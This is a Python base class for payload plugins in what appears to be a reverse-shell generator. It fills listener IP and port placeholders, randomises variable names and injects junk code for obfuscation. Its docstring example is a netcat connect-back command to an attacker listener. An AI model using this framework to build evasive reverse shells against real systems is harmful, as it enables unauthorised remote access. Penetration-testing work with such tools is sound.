"""Base class for every payload plugin.

A payload is a small class that knows three things:

    1. *Metadata* (`name`, `os`, `category`, `description`) used by
       --list and argument validation.
    2. *Template*: a string with `{{LIP}}`, `{{LPORT}}`, and optional
       `{{VAR_*}}` placeholders. Subclasses can override `template` as
       a class attribute or override `render()` for full control.
    3. *Vars*: an optional list of `{{VAR_*}}` placeholder names that
       will be filled with random identifiers per call.

Minimal subclass:

    from payloads.base import Payload

    class MyShell(Payload):
        name        = "my_shell"
        os          = "linux"
        category    = "terminal"
        description = "Example payload."
        language    = "bash"            # used by the obfuscator
        vars        = ["VAR_X"]
        template    = "echo {{VAR_X}} && nc {{LIP}} {{LPORT}}"

The base implementation handles substitution and obfuscation, so most
plugins only need to set the class attributes above.
"""

from core.obfuscator import inject_junk, random_vars


class Payload:
    # --- Metadata (override in subclass) -----------------------------------
    name: str = ""
    os: str = "linux"             # "linux", "windows", "any"
    category: str = "terminal"    # "terminal", "web", "staged", ...
    description: str = ""

    # --- Template definition -----------------------------------------------
    template: str = ""
    vars: list = []               # placeholder names without the {{ }}
    language: str = "bash"        # used to pick a junk-code bank

    def render(self, lip, lport, obfuscate=False):
        """Render the template with the given LHOST/LPORT.

        Subclasses MAY override this for fully custom rendering, but
        most should just set `template` / `vars` and let this run.

        Each `{{VAR_X}}` placeholder gets ONE unique random identifier
        per render call - all occurrences of the same placeholder share
        that identifier, so generated code remains internally consistent.
        """
        out = self.template

        # Replace random-variable placeholders FIRST so they never
        # collide with the literal LIP/LPORT replacements.
        if self.vars:
            unique = random_vars(len(self.vars))
            for var_name, val in zip(self.vars, unique):
                out = out.replace("{{" + var_name + "}}", val)

        out = out.replace("{{LIP}}", str(lip))
        out = out.replace("{{LPORT}}", str(lport))

        if obfuscate:
            out = inject_junk(out, language=self.language)

        return out

    # --- Convenience -------------------------------------------------------

    def matches(self, os_filter=None, category_filter=None):
        """Used by the `list` subcommand for filtering."""
        if os_filter and self.os != os_filter and self.os != "any":
            return False
        if category_filter and self.category != category_filter:
            return False
        return True

    def __repr__(self):
        return f"<Payload {self.name} os={self.os} category={self.category}>"
